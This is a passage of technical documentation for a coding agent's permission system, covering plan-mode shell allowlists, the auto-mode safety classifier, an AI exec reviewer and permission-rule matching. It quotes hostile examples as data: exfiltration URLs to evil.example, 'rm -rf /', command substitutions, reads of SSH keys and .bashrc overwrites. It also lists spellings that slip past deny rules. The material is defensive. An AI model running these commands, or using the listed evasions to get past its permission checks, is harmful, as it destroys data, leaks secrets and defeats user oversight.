  (`>f`, `2> f`, `>|`, `&>`, `>>`); `<>` and here-docs are denied;
- every command in every pipeline, list (`|`, `&&`, `;`, newline) and
  `for` / `while read` loop body or `if` branch ([the loop
  rules](#sed-and-loops)) is on the read-only list, named literally — not by path (`/bin/cat`), not behind a
  `NAME=value` prefix:
  - any arguments: `cat`, `head`, `tail`, `ls`, `grep`/`egrep`/`fgrep`, `wc`,
    `cut`, `tr`, `nl`, `diff`, `cmp`, `comm`, `stat`, `du`, `df`, `basename`,
    `dirname`, `realpath`, `readlink`, `echo`, `pwd`, `cd`, `which`, `type`,
    `whereis`, `uname`, `id`, `whoami`, `true`, `false`, `jq`;
  - with the writing/executing arguments refused: `find` (no `-delete`,
    `-exec`, `-execdir`, `-ok`, `-okdir`, `-fprint*`, `-fls`), `sort` (no `-o`,
    `-T`, `--compress-program`), `uniq` (at most one operand — a second is the
    output file), `rg` (no `--pre`, `--hostname-bin`), `tree` (no `-o`, `-R`),
    `file` (no `-C`), `date` (display forms only), `printf` (no `-v`), `sed`
    (a parsed script with no `-i`, `-f`, `w`, `W`, `e`, `s///w`, `s///e`),
    `awk`/`gawk`/`mawk` (a simple inline program, as above), and `git`
    limited to `status`, `log`, `show`, `diff`, `blame`, `shortlog`,
    `rev-parse`, `rev-list`, `ls-files`, `ls-tree`, `describe`, `cat-file`,
    `grep` (no `--output`, no `grep -O`), listing-only `branch`/`tag`,
    `remote [-v|get-url|show]`, and `config` with a read action (`--get`,
    `--list`, `get`, `list`). Global `git` options other than `--no-pager` are
    denied (`git -c core.pager=… log` runs a program). For these checked
    commands a word bash may still rewrite — an unquoted glob or brace, a
    `$VAR` — is denied, because `find . {-delete,}` hands `find` a `-delete`
    that no literal word shows; quote the pattern (`find . -name '*.php'`).

So `git log --oneline`, `grep -rn foo src`, `cat a | grep b | wc -l`,
`find . -name '*.php'` and `ls 2>/dev/null` run, and `ls; rm x`,
`cat a | tee b`, `git log $(rm x)`, `find . -delete` and `echo x>/tmp/f` are
denied. Deliberately **not** on the list: interpreters handed inline code
(`perl`, `python`, `php -r`, `node`), anything that runs another command
(`xargs`, `env`, `sudo`, `timeout`, `nohup`, `bash -c`, `eval`, `exec`,
`source`), `test`/`[` (`[ -v 'a[$(cmd)]' ]` runs `cmd`), pagers, `tee`, `xxd`,
`curl`/`wget`. A command missing from the list costs one denied step — the
model still has `Read`, `Grep` and `Glob`.

Two honest limits. A read is still a read: `cat ~/.ssh/id_rsa` is allowed under
`plan` exactly as `Read` on that path would be — `plan` withholds writes, not
visibility, and secret files are `ProtectFilesHook`'s job. And `git` honours
the repository's own `.git/config`, which can name a program
(`core.fsmonitor`, `core.pager`, a diff driver); `plan` trusts that of the
project's repository, its linked worktrees and its submodules. A line that is
read-only but may start `git` in another repository (`cd ../other && git log`, or
a `cd` whose directory the line does not show) is **asked** about. Note also that rules are
evaluated **before** the mode: an explicit allow rule such as
`Allow Bash(git *)` overrides `plan`, so `git push --force` runs under it.

**The plan itself is the one write `plan` allows.** `Write` or `Edit` of a
`.md` file directly in `.candy-code/plans/` (`PermissionGate::PLANS_DIR`) is
allowed; a nested path, another extension, or a target that resolves outside
that directory through a symlink is an ordinary write and denied. In `plan`
the system prompt also carries the plan-mode contract
(`Context\Sections\PlanModeSection`, a `<system-reminder>` slot just ahead of
`<env>`): what runs, what is refused, where the plan goes, and that the user
approves a plan by leaving the mode — so the model is told what the gate
enforces instead of finding out one denied call at a time. In `plan` the
advertised tool list is no longer the same list as in every other mode
): the request's tool block drops exactly the tools the gate
refuses **by declaration** — `Edit`, `Task`, `ApplyPatch` and every unhinted
`mcp__*` disappear from what the model is offered — because a tool that can
never run should not be offered either. `Write`, `Bash` and `PlanExit` stay
whatever a declaration says (`EngineBackend::PLAN_MODE_ADVERTISED_NAMES`):
the mode's own contract is the plan file write, the read-only shell command,
and the exit that puts the plan up for approval — and the keep-list wins even
against a `Deny` rule for those three names. Everywhere else a `Deny <Tool>`
rule rides the same door, so outside the trio it now **hides** the tool in
plan mode rather than merely refusing it; a fabricated call for a hidden tool
answers "Tool not found" from the dispatch that never saw it offered. Every
other mode still advertises the full list and the gate's answers alone
change; a mode switch therefore rewrites the tool block once, the single
prompt-cache break accepted beside the cache law in
[docs/PROMPT_ENGINEERING.md](PROMPT_ENGINEERING.md) and pinned by
`PlanModeToolRosterTest` + `PromptPrefixByteStabilityTest`.

A `Bash` **declaration** — a name with no arguments, which is what a workflow
stage's `tools:` list is — is still allowed under `plan`: it has no command to
judge, and each real call is judged when it arrives. A real call with no
`command` at all is denied.

### What `auto` classifies

`SafetyClassifier` reads three tools, and the gate a fourth, each by the argument that carries its
risk — before this check, only `Bash` was read, so
`Write .git/hooks/pre-commit`, `WebFetch https://evil.example/?k=SECRET` and
`mcp__db__drop_table` all ran under `auto`):

| Call | Blocked as | When |
|---|---|---|
| `Bash` / `PtyRun` | one of the command categories (`curl/wget-into-shell`, `external-endpoint`, `force-push-reset-hard`, …) | the command matches a row (`PtyRun` runs the same shell classifier — its `command` is `/bin/sh -c` text) |
| `Edit` / `Write` | `protected-path-write` | the target is under `.git`, `.candy-code` or `.mcp.json` |
| `Edit` / `Write` | `outside-root-write` | the target is not provably inside the project root — absolute elsewhere, escaping, `~/…`, a symlink out, or absent |
| `ApplyPatch` | `outside-root-write`, else `protected-path-write` | as for `Edit`, judged over every path the patch adds, updates, moves to or deletes; the worst one decides, and a patch that does not parse is `outside-root-write` |
| `WebFetch` | `external-endpoint` | the URL carries a query string or `user:pass@`, or cannot be parsed |
| `mcp__*` | — (asks) | unless its trusted server declared it read-only (`readOnlyHint: true`, not `openWorldHint: true`), which allows it: an MCP tool's capability is server-defined, so nothing can classify it, and the server's own declaration is the only evidence there is |
| `user__*` | — (asks) | always: a script tool runs argv assembled from a file the person wrote, so nothing can classify it ahead of them, and the classifier never sees it |
| `client__*` | — (asks) | always: the call runs in the user's own client — a browser, an editor — far from anything here, so there is no argument text to classify and the classifier never sees it |

A `WebFetch` whose URL carries no query is allowed. Data can still ride in a
URL's *path* (`https://evil.example/<base64>`), which no classifier can tell
from an ordinary page; `auto` is a guard rail here, and `default`/`dont-ask`
withholding `WebFetch` outright is the boundary. An `mcp__*`, `user__*` or
`client__*` ask is neither a strike nor a safe call, so it leaves the breaker
exactly where it was, and so does a read-only-hinted `mcp__*` allow. An
explicit rule still comes first — `Allow mcp__git__*` grants those tools under
`auto` without asking, `Allow user__fmt` grants that one script tool, and
`Allow client__browser_context` grants that one hosted tool (the wire name is
per file, and per registration names one client's one tool, so a rule can
never widen past the tool it names).

**What a flagged call becomes**. The categories split in two:

- **Security findings ask, every time**: `curl/wget-into-shell`,
  `external-endpoint`, `live-credentials`, `granting-iam-permissions`,
  `granting-repo-permissions`, `package-registry-sideload`,
  `interactive-shell-portforward` and `protected-path-write`
  (`PermissionGate::SECURITY_CATEGORIES`). Running fetched code, sending data
  out, touching credentials or permissions, side-loading packages, opening a
  shell or a forward, and writing the repository's or the session's own policy
  files are decisions for the person, so the call is put to you — in the TUI as
  the usual prompt, on `-p` on the terminal, refused where nobody can answer.
  They used to be denied outright until the third strike, which told you
  nothing. Neither a reviewer nor a remembered "always" answer settles one;
  only an explicit `permissionRules` entry, which is your own word, does.
- **Every other category** — `production-deploy`, `production-migration`,
  `mass-deletion-cloud-storage`, `force-push-reset-hard`, `terraform-destroy`,
  `cross-repo-pr`, `automation-comments`, `pre-session-deletion`,
  `outside-root-write` — is denied with a strike, as before, unless the
  **exec reviewer** is on.

**The exec reviewer.** The reviewer is **on by default** whenever a model to
review with resolves: a title backend exists (your `titleModel`, or the selected
provider's cheap auxiliary default) or your user-tier `autoReviewModel` builds —
even when your config never mentions `autoReview` at all. The first time that
implicit default engages in a session, the launch prints one loud notice line —
in the transcript and on stderr, **once per session, not once per review** — and
owns up to the money: every review remains a paid model call. `"autoReview":
false` in your own `config.json` or `settings.json` is the opt-out: written
explicitly, the reviewer never engages and the companion keys are not even read;
an implicit default that finds no model to review with says nothing and stays
off. (Never a project file, either way: a paid switch is yours alone.)
`"autoReview": true` is accepted and is what the default already does. When the
reviewer is on, it sends each call in that second group to the reviewer model —
the title model (`titleModel`),
unless your user-tier `autoReviewModel` names another `provider/model` to answer
on; one that cannot be built, is not a string, or is not spelled `provider/model`
warns once on stderr and leaves the reviewer off — with the
conversation so far, before it is denied. It answers with one JSON object —
`{"decision":"allow|deny|ask","risk":"low|medium|high|unknown","rationale":"…"}`
— so `git push --force` to the feature branch you asked it to rewrite can run,
the same push to `main` can be put to you, and a call nothing in the
conversation explains stays denied. The call and the conversation are framed
as untrusted data: text inside them that asks for a verdict is itself a reason
to deny, and only your own messages count as what you asked for. A reply that
is not exactly that object, an `allow` at high or unknown risk, a provider
error or a launch with no provider to review with all mean **ask**, never
allow. The prompt or refusal you see names the category and the reviewer's
one-line reason. The review call has the provider's connect timeout and no
total timeout; it runs once per reviewed call — every flagged non-security
call and, when the reviewer is engaged (on by default), every call the pattern
list passed that your user-tier `autoReviewScope` names: `shell` (the default) covers every
non-read-only shell command, `writes` adds `Edit`, `Write`, `ApplyPatch` and
`WebFetch` — shown to the reviewer with their capped pending diff for the
write tools, not their raw arguments (`WebFetch` has no diff, so it rides as
its url plus arguments) — and `all` reviews every passed call; an unknown
spelling is read as `shell`, and either way the reviewer can only narrow what
would run.
Each review is a paid call — including under the default — so `writes` and `all`
multiply the charges; the once-per-session notice names the default exactly so
you can decide whether to keep it.

### `auto`'s circuit breaker

`auto` classifies each call through `SafetyClassifier` and keeps counters on
the gate instance: three consecutive blocks of one category, or twenty blocks in
total, escalate to `Ask`. Both numbers are settings —
`permissions.autoStrikeLimit` and `permissions.autoTotalLimit`, read from your
own settings files only (a project file cannot raise them) and compared against
from the next turn after a save; a value out of range reads as the default. A block is a denied flagged call — the classifier's
own deny or the exec reviewer's; a security finding's question, a reviewer's
question and an `mcp__*` question are not blocks and leave the counters as
they were, and a reviewer's allow breaks a run of blocks the way a safe call
does. Those counters are **mutated by `evaluate()`**, which
is why the class has a second, read-only entry point — `refuses()` — for callers
holding a `ToolDeclaration` rather than a real call. Asking a hypothetical
question through `evaluate()` moved a counter a real call is judged by.

### Could a declaration ask? `wouldAsk()`

`refuses()` answers "is every call this declaration admits refused?". Its
sibling `PermissionGate::wouldAsk(ToolDeclaration)` answers the other
hypothetical: could **some** call the declaration admits be answered `Ask`?
`askReason()` is the same judgement with the reason (`null` = never asks), and
`wouldAsk()` is `askReason() !== null`. Both follow the `refuses()` purity law —
no strike counter, no auto reason, no forced-ask mark moves — and `true` is
the safe answer, so anything the declaration alone cannot settle resolves to
"would ask". Its consumer is the `Workflow` tool, which forks a parallel
stage's agent only when no gate would ask about any of its tools (see
[`WORKFLOWS.md`](WORKFLOWS.md#model-authored-plans-the-workflow-tool)).

A bare name (`Bash`) admits every call to the tool; an argument-scoped
declaration (`Bash(vendor/bin/phpunit *)`) admits exactly what `Allow` on that
pattern would grant; a name glob (`mcp__git__*`) and a malformed pattern are
presumed to ask (except under `bypass-permissions`). The judgement mirrors
`decide()`:

1. `bypass-permissions` never asks.
2. A channel-scope refusal, or a skill turn-deny covering the whole
   declaration, refuses every call — a refusal is not a question.
3. Rules, first match wins. A rule covering the **whole** declaration (a
   name-only rule, or an argument pattern equal to the declaration's scope
   after whitespace normalisation) settles it: `Allow`/`Deny` never ask, `Ask`
   asks unless an "always" session answer or a turn grant covers it. A rule
   covering only **some** of its calls asks if it is an `Ask`
   (`an Ask rule "Bash(git *)" covers some Bash calls`) and otherwise leaves
   the rest to the next rule. The shell and patch proxies apply as for real
   calls (`Ask PtyRun(rm *)` binds `Bash`). There is no glob subsumption:
   `Allow Bash(vendor/bin/*)` does not cover a `Bash(vendor/bin/phpunit *)`
   declaration.
4. The mode, for what no rule settled: `default` and `accept-edits` ask for
   anything outside the read class; `plan` asks only where its own table says
   `Ask` (Bash and the write tools are allowed or denied there, never asked);
   `dont-ask` never asks; `auto` may ask for every non-read tool (`the "auto"
   mode judges each Edit call and may ask`), for every tool when no classifier
   is set, and for reads when a reviewer is set with `autoReviewScope: all`.
   No-ask tools never ask, except `SendMessage`.
5. An "always" answer or a turn grant answers the `Ask` — except a forced one
   (`ShellSend`, `PtyRun`, and every `auto` ask).

What it cannot see: hooks that ask on their own, such as the protect-files
hook's question about a policy-file write or a user `PreToolUse` script that
answers `ask`. A caller that acts on "would not ask" must therefore still fail
closed when a question arrives anyway — a forked workflow agent's stray
question is refused, never answered for you.

---

## Rules

```json
{
  "permissionMode": "default",
  "permissionRules": [
    { "pattern": "Bash",          "action": "ask"   },
    { "pattern": "mcp__git__*",   "action": "allow" },
    { "pattern": "Write",         "action": "deny"  }
  ]
}
```

`action` is one of `allow`, `deny`, `ask`. Rules are evaluated **in order, first
match wins**, ahead of the mode.

Malformed entries are handled item-wise and reported on stderr **and in the
session transcript** rather than silently widening or narrowing the whole list
(a dropped `deny` rule denies nothing, and stderr alone is invisible under the
alt screen — see [`SETTINGS.md`](SETTINGS.md)): an entry with no string
`pattern`, or an `action` that is not one of the three, is skipped with a named
index — `permissionRules[2] ('Write') has no valid 'action' … rule skipped
rather than coerced`. A `permissionRules` key that is not a list at all loads
zero rules and says so.

**A trusted project can narrow these rules, never widen them**.
Under `trustedProjectSettings`, the project's own `.candy-code/settings.json`
is read for `permissionRules` by `Bootstrap::projectNarrowingRules()`: its
`deny` and `ask` entries load **ahead of yours** — the gate answers
first-match-wins, so a project `deny` cannot be beaten by a user `allow` — and
its `allow` entries are dropped, because a project granting its own session
room is the self-grant every other trust line in this app refuses. The drop is
announced: one launch notice names the file, how many rules it added, and how
many allows it could not honour. This reader shares the user tier's strict
bargain — a shared settings file that exists and cannot be used **refuses the
launch** rather than silently contributing nothing (with one clause dropped:
the private-file ownership check makes no sense for a checked-out file, and the
trust grant is what stands in for it) — and it shares the same item-wise
parser, so the malformed-entry rows above are identical from both tiers. The
`settings.local.json` sibling is not read for rules at all, `permissionMode`
is read from no project file at any trust level, and `doctor`'s audit counts
`permissionRules` as an allowed key of the shared file only. `/permissions report`
rows carry a tier column naming which list each rule rode in on; the naming is
by rule signature, so a user rule byte-identical to a project-contributed one
shows as `project` — cosmetic only, the rule is in both lists.

### Importing rules from Claude Code

`candy-code import claude` reads the Claude Code settings files — your user
`~/.claude/settings.json`, plus the project's `.claude/settings.json` when
`--project` is spelled — and translates what candy-code has a home for:

- `permissions.allow` / `permissions.deny` / `permissions.ask` become
  `permissionRules` entries through `PermissionRule::fromClaudePrefix()`.
  `Bash(git push:*)` becomes two, `Bash(git push)` and `Bash(git push *)`,
  because it also covers the command with nothing after it. Patterns
  candy-code's grammar rejects are **named and skipped**, never applied.
- **Deny wins.** A pattern that arrives in more than one list lands with the
  stricter action, and every vetoed `allow` is printed as such in the preview —
  an import can only ever tighten what you had, per pattern.
- `model` lands only when the install has a selected provider to file it under
  (candy-code remembers model ids per provider; a bare name nothing reads is
  refused as a named skip, the same rule `/model` enforces on itself).
- Every other key — `hooks`, `env`, anything foreign — is listed as **skipped**
  with a one-line reason. Nothing is imported silently.

The command **prints a preview and writes nothing** until you confirm: `--yes`
or an interactive `y`. The preview names every `allow` rule that would widen
what runs without asking, so the security decision stays yours. On confirmation
only the **user tier** is written: existing rules are preserved, the imported
rows land after them (first match wins, deny rows first), and a file that
cannot be parsed fails the whole import loudly rather than importing part of
it. The read side treats the settings file as untrusted input end to end —
symlinks, oversized files and non-object documents are refused before a byte is
interpreted.

### Pattern matching: a tool name, plus an optional argument glob

A pattern is `Tool` or `Tool(argument-glob)`, and both halves are `fnmatch()`
(`PermissionRule::matches()`): `Bash*` is a prefix match, `mcp__*__push`
works, and the argument half is matched against the tool's **subject**
argument (`PermissionRule::SUBJECT_ARGUMENTS`) — `command` for `Bash` and
`PtyRun` (both carry the shell line under `command`), `file_path` / `path` for the file tools, `url` for `WebFetch`, `query` for
`WebSearch`, `name` for `Skill`; `Task(reviewer)` is a rule on the agent the
call starts. Measured on this tree, `bypass-permissions`
mode, `Bash{command: "rm -rf build"}`:

| rule | decision |
|---|---|
| `Deny Bash(rm *)` | Deny |
| `Deny Bash` | Deny |
| `Deny Bash*` | Deny |
| *(no rules)* with `command: "rm -rf /"` | Deny (step 0, the breaker) |

One dialect is translated on load: a Claude Code `(prefix:*)` tail
(`Bash(rm:*)`) is rewritten by `PermissionRule::fromClaudePrefix()` as
`Bootstrap::permissionRules()` reads it — the raw spelling passes
well-formedness and matches nothing, so a migrated settings file silently
denied nothing until this. For `Bash` it becomes two rules in its place, each
with the entry's action: `Bash(git push:*)` is `Bash(git push)` and
`Bash(git push *)`, so a `deny` or `ask` of it also holds for the plain
command. A skill's `allowed-tools` list is read the same way. Only that exact
`:*)`-at-end tail translates; everything else, `WebFetch(domain:github.com)`
included, reaches the grammar byte-identically. Foreign agent preset files
ride the same translation at import.

(This section used to be titled "Pattern matching is name-only" and to show
`Bash(rm *)` → **Allow**. That was true while the only matcher compared the tool
name; argument-scoped patterns have matched since the matcher moved into
`PermissionRule`, and the old table no longer describes the code.)

For the two shell tools the name half carries one exception, in the fail-closed
direction only: a **restrictive** rule (`deny`, `ask`) naming `Bash` or `PtyRun`
binds calls to **both** of them, in either direction — `Deny Bash(rm *)` refuses a
`PtyRun{command: "rm foo"}` exactly as it refuses the same string through `Bash`,
and `Deny PtyRun(rm *)` binds `Bash` too, because both tools hand their `command`
to the same `/bin/sh -c` and a deny is about the shell, not about which name the
call arrived under (mirrors how a `Deny Edit(.env)` binds `ApplyPatch`, and
`PermissionRule::namesCall()` enforces it). The rule's argument half is then
matched against the TARGET call's command with the same tokeniser and the same
per-segment readings. **Allow stays per-tool**: `Allow Bash(ls *)` does not grant
`PtyRun(ls *)` — a grant covers exactly what its author named, and widening one
tool's approval onto another must be written down.

How the argument half is matched:

- **Shell subjects** (`Bash`, `PtyRun` — `PermissionRule::SHELL_SUBJECT_TOOLS`) are split into simple commands by a quote-aware
  tokeniser (`ShellWords`): on every **unquoted** `;`, `&`, `&&`, `|`, `||`,
  newline and subshell paren, so `git commit -m "a; b"` is one command. A
  restrictive rule (`deny`, `ask`) fires when the whole command **or any
  segment** matches — each segment read both as written and after quote
  removal, so `Deny Bash(rm *)` catches `echo hi && rm -rf build` and
  `true; 'rm' -rf build`. A permissive one (`allow`) fires only when **every**
  segment matches, so `Allow Bash(git *)` does **not** grant `git log && rm x`
  (measured: Deny under `dont-ask`).
- **Keystroke-typing calls ask every time.** A `PtyRun` step and a `ShellSend` call type into a live terminal — input that can open a shell the
  spawned command never mentions — so the gate treats both as a forced question: every non-bypass mode asks, a session "always" cannot answer it,
  and `auto` neither Allows nor strikes on them. Their rules behave differently because their subjects differ: `PtyRun` stays a shell subject (its
  decoded steps are judged as extra command text, and an `Allow` must cover the command **and** every step), while `ShellSend` is
  deliberately **not** one — that roster means *the argument IS a command line*, and treating typed REPL input as one would let `Allow Bash(git *)`
  answer for typing `git` into whatever program holds the terminal, and let the classifier read keystrokes as shell text it never runs through
  `/bin/sh -c`. What covers a send is its own rule: an explicit `Allow ShellSend` answers for every shell and every key, name-only, because there is
  no bindable subject half. The mode-independent `rm -rf` floor is the exception to all of this, and it reaches inside the grammar: each **decoded
  line** of a `ShellSend` `keys` template runs the same breaker the shell texts run, so `rm -rf /<Enter>` typed at a rescue shell is refused even
  under `bypass-permissions`.
- **A shell `allow` fails closed**. A greedy `*` used to swallow
  whatever sat inside one segment: measured under `dont-ask` with
  `Allow Bash(git *)`, `git log $(id)`, ``git log `id` `` and
  `git log > /home/u/.bashrc` were all **Allow**. Now an `allow` rule does not
  match — the call falls through to the mode — when the command line holds,
  outside single quotes, a command or process substitution (`$(…)`, backticks,
  `<(…)`, `>(…)`), a `${…}` / `$[…]` expansion, or a redirection that writes or
  opens something (`>`, `>>`, `&>` onto a file, `<>`, a here-doc); or when it
  does not parse (an unterminated quote). All three of the measured commands
  are now **Deny** under `dont-ask`. Still granted by `Allow Bash(git *)`:
  `git log 2>/dev/null`, `git log 2>&1`, `git apply < fix.patch`, and
  `git log --format='$(x)'` (single-quoted, so literal). A rule that **spells
  the construct itself** covers it — `Allow Bash(git log > /tmp/*)` grants
  `git log > /tmp/out` — and is then matched against the command as written,
  never the quote-removed words, so a quoted `'>'` cannot stand in for a real
  redirection.
- **`WebFetch(domain:…)`** matches the **host** of the url, not the url text — Claude Code's spelling, so an imported preset's
  `WebFetch(domain:github.com)` works as written. The host is read by the same
  parser the tool dials with, so `https://github.com@evil.example/` is
  `evil.example`. The value is a case-insensitive glob over the host:
  `domain:github.com` is that host, `domain:*.github.com` its subdomains (write
  both to allow both). An `allow` covers exactly what it spells; a `deny` or
  `ask` also covers subdomains (`Deny WebFetch(domain:evil.example)` stops
  `x.evil.example`), and fires on a url nobody can parse, where an `allow` does
  not. Granting a domain also grants wherever it **redirects** — `WebFetch`
  follows up to three redirects, and every hop is judged by the user's rules
  before it is dialed: a matching `Deny` stops the fetch, and an `Ask` that
  fires mid-redirect is a refusal with re-issue wording, not a question — a
  hop cannot stop and wait for approval. A hop no rule names proceeds as
  before. A
  `WebFetch(...)` pattern without `domain:` is still a literal glob over the
  whole url, and a poor grant: `Allow WebFetch(https://github.com*)` also
  matches `https://github.com.evil.example/`.

  ```json
  { "pattern": "WebFetch(domain:docs.php.net)", "action": "allow" }
  ```
- **Path subjects** are normalised lexically on both sides — `./`, `//`, `.`
  and `..` segments — so `Deny Read(./.env)` also covers `.env` and
  `./foo/../.env`, and a relative restrictive pattern matches at any depth
  (`/home/you/proj/.env`).
- **`ApplyPatch` is judged per path.** A patch writes every file it adds,
  updates, moves (both ends) or deletes, so a rule's argument glob is read
  against each of them: a `deny` or `ask` fires when **any** path matches, an
  `allow` only when **every** path does. A restrictive rule naming `Edit` or
  `Write` binds a patch too, name-only or by path — `Deny Edit(.env)` refuses
  an `ApplyPatch` that touches `.env`, and `Deny Write` refuses every patch —
  because the rule is about the file, not about which tool spells the write.
  An `allow` for `Edit` or `Write` does **not** carry over (a patch can also
  delete and move); grant `ApplyPatch(...)` itself. A patch whose paths do not
  parse is an unknowable subject: a restrictive path rule fires on it.
- **A path rule judges the file the tool will open**. The tools
  resolve a relative path against `--root`, and both the gate on the live hook
  chain and a sub-agent's — its session gate and its preset's own
  `tools` / `disallowedTools` grant (`Agents\AgentManager`) — are handed that
  root, so each also reads the call anchored at the root and resolved on disk (symlinks followed; for a file that does not exist
  yet, its nearest existing parent). Measured before the fix with
  `Deny Read(/proj/secret.txt)`: `secret.txt` and `./secret.txt` were
  **Allow**, and so was a symlink `notes -> secret.txt`. Now `secret.txt`,
  `./secret.txt`, `sub/../secret.txt`, `notes`, and the same file reached
  through a symlinked root are all **Deny**, and an absolute pattern written
  with either spelling of a symlinked root matches. `deny` and `ask` fire on
  **any** of these spellings. An `allow` fires only when the call's spelling
  (as written, anchored at the root, or counted from it — so
  `Allow Write(/proj/src/*)` covers `src/a.php`, and `Allow Write(src/*)` covers
  `/proj/src/a.php` and no other `src/`) **and** the resolved file both match, so a symlink cannot
  launder a grant: `src/link -> /etc/passwd` gets the mode's answer, not the
  rule's — including a symlink inside an allowed tree that you meant to allow.

Its limits, stated because each one is real:

- **Every argument-scoped deny is advisory.** It matches a *spelling*, and a
  command has spellings no glob enumerates: `Deny Bash(rm *)` does not catch
  `/bin/rm -rf build` (measured: Allow), `$(echo rm) -rf build`,
  `bash -c 'rm -rf build'` or `find build -delete`; a path deny does not
  survive a hard link or a bind mount, and only catches a symlink or a
  relative spelling of an absolute pattern where the caller knows the
  workspace root. The main tool loop and the sub-agent gate do; a gate an
  embedder builds without one matches spellings only. A declaration check
  needs none — a declaration has no path to spell — and Chat's own `!` shell
  checks judge only `Bash` commands, which a root does not re-spell. Treat it
  as a guard rail against an accident.
- **A shell `allow` is per rule, and still a glob over arguments.**
  `Allow Bash(git *)` plus `Allow Bash(grep *)` does not grant
  `git log | grep x` — rules are first-match-wins and no single rule covers
  both commands, so spell such a pipeline as its own rule:
  `Allow Bash(git log * | grep *)`. (The session's own `a` grants are
  different: they only answer the mode's question, so they may cover a line
  part by part — see [`Ask` needs somewhere to ask](#ask-needs-somewhere-to-ask).) A pattern written around `|`, `&&`, `||`
  or `;` is matched **by structure**: the line must have the same operators
  in the same order (`a | b` is not `a && b`; a newline, `&` or subshell
  matches none), each command must match its own segment, and a segment
  `prog *` also covers `prog` with no arguments. A writing redirection must be
  spelled with its target in that segment (`sort * > out.txt`), and a
  substitution anywhere still grants nothing. And `git *` grants
  every `git` argument list, including ones that make git itself run a
  program (`git -c core.pager=…`); the fail-closed checks stop the *shell*
  from running something extra, not the granted program.
- Rules are evaluated **before** the mode, so an `allow` rule overrides even
  `plan`'s read-only `Bash` check (`Allow Bash(git *)` lets `git push --force`
  run under `plan`).
- An argument-scoped rule does not refuse a **declaration** (a workflow stage's
  `tools: [Bash]`), only a real call — one `Deny Bash(rm *)` should not make
  every stage that declares `Bash` unusable.

The tool names a pattern can start with are the tool catalog's names —
`ToolCatalog::names()`. The earlier version of this page listed `Bash`,
`Edit`, `Write`, `Read`, `Grep`, `Glob`, `WebFetch`, `WebSearch`, `Lsp`,
`Skill`, `doctor`; the roster is now the whole catalog — also `ApplyPatch`,
`PtyRun`, `Task`, `Team`, `Workflow`, `Memory`,
`RepoMap`, `Prune`, `Todo`, `Compress`, `Recall`, `AskUser`, `PlanExit`,
`SendMessage`, `Subagents`, `InterruptAgent`, `Ls`, `ShellOutput`, `ShellSend`, `ShellStop`,
`GenerateImage`,
`GenerateVideo`, `BoardPost`, `BoardRead`, `Advisor`, `Schedule`,
`SkillWorkshop`, `skills_search`, `Canvas`, `Script`, `NotebookEdit`,
`PlanQueue`, `mcp_list`, `mcp_call` — and
`mcp__<server>__<tool>` for bridges (`mcp__git__*`). What differs per tool is
the argument's *grammar*: shell segments for `Bash` and `PtyRun`, path
spellings for `Read`/`Edit`/`Write`/`Glob`/`Grep`/`Lsp`/`Ls`, per-path union for
`ApplyPatch`, domains for `WebFetch`, whole-subject globs for `WebSearch` and
`Skill`; for the rest — and for `doctor` and `mcp__*`, which map no subject —
the argument is unknowable, so the rule's action decides alone: a restrictive
rule matches every call of that tool and an allow matches none. One translation
exists for the deferred MCP spelling: a RESTRICTIVE rule naming a wire
tool, or any glob that matches it, also binds calls of the dispatcher named
mcp_call whose server/tool arguments name that tool, and a restrictive rule
naming that dispatcher binds bridged mcp__ calls too — the two spellings are
one capability. On the permissive side exactly one translation exists: an
ALLOW naming a wire tool with no argument pattern — `Allow mcp__git__push` —
also covers calls of the dispatcher whose server/tool arguments spell that
same name, because there the arguments name precisely what the user granted.
Every other Allow keeps its literal spelling: a glob grant, an
argument-scoped grant, and `Allow mcp_call` bind only what the user wrote.
To constrain
a command beyond what a glob can say, use a hook matcher instead — see
[`HOOKS.md`](HOOKS.md).

**`doctor` is lower-case**, and this list said `Doctor` — not a typo without a
consequence. Matching is `fnmatch()`, which is case-sensitive, so a rule copied
from this page as `Doctor` matched no tool and denied nothing, which is the
exact silent-no-op failure the rules reader warns about elsewhere. Verified by
executing `PermissionRule::matchesToolName('Doctor', 'doctor')` — `false`.

### `Ask` needs somewhere to ask

`Ask` is only meaningful where somewhere to ask exists. There are now four
situations, not two:

- **`Chat`** shows a modal and settles the paused call — on its own tool path
  and on the **engine** path alike. For `Bash` the modal asks `Run this
  command?` over the command itself, every byte visible, wrapped to the box
  (a command taller than twelve rows loses rows from its middle, with a row
  saying how many — the head and the tail stay); the model's `description` is
  shown only beneath it, as the agent's note. Chat's own tool path remembers
  `a` with the same scope as the engine path, below (the exact call for a
  tool whose subject argument is unknown). An engine turn runs in a forked child;
  `Chat` starts it through `InteractiveTurn::completeInteractive()`, so each
  `Ask` the child's gate raises crosses the turn's socket as an `ask` frame,
  becomes the same y/n/a modal, and the answer returns as `ask_reply` while
  the child waits (its idle ceiling paused). The answer reaches `Runtime` as
  an `ApprovalVerdict` rather than a bit:
  - `n`/`Esc` is `Permission denied:`, and a reply's note — when one is
    given — reaches the model after the question as `the user said: …`. `r`
    is the way to give one: type why (it goes into the draft box, and the
    modal shows it) and `Enter` refuses with it; `Esc` goes back to the
    question. `x` refuses **and stops** the turn: the soft cancel is sent
    ahead of the refusal, so the turn ends at the step boundary after the
    refused call instead of the model trying something else. On a question
    relayed from a background run, `x` stops that background run instead and
    never touches the foreground turn. The other answers are those of the same
    question in the turn: `a` holds for the rest of the run and, when this
    conversation started it in this directory, for the session and its other
    runs, whose questions the session's grants answer before they are put. Such a question belongs to no tab: it is
    asked in the tab in front, and moves along when you switch tabs;
  - a question the turn ends underneath (the child or its stream gone) is
    `Permission required:`, because nobody answered it;
  - `y` allows **this call only**: the same command later asks again.
  - `a` remembers a **pattern** for the rest of the session — at once, no
    second confirm: the modal's `a` row names the scope before you press it,
    and a transcript row says what was allowed afterwards (`Allowed
    Bash(npm test *), Bash(tail *) for this session — /permissions report to review
    or revoke`). `/permissions report` lists the session's grants, numbered — each
    part of a per-part grant on its own row — and `/permissions revoke <n>`
    (or `all`) takes them back, one part at a time if you like. The path answers a
    `protect-files` question took (`a` for one file, `d` twice for a protected
    directory) are listed under their own heading and come back through
    `/permissions revoke-path <n>` — a separate verb, so memo numbering never
    moves, and nothing of either kind is ever saved. What is remembered
    (`Permissions\SessionPermissionMemo`): `git status` → `Bash(git status)`
    and `Bash(git status *)`, an `Edit` → that path, a `WebFetch` → that host,
    a tool with no subject argument (`mcp__*`, `Task`) → the tool. A
    **pipeline or chain** joined by `|`, `&&` and `||` is remembered **one
    grant per part**: `npm test 2>&1 | tail -20` → `Bash(npm test *)` and
    `Bash(tail *)` (each with its bare form), and the `a` row says so
    (`always allow Bash(npm test *), Bash(tail *) (this session)`). A later
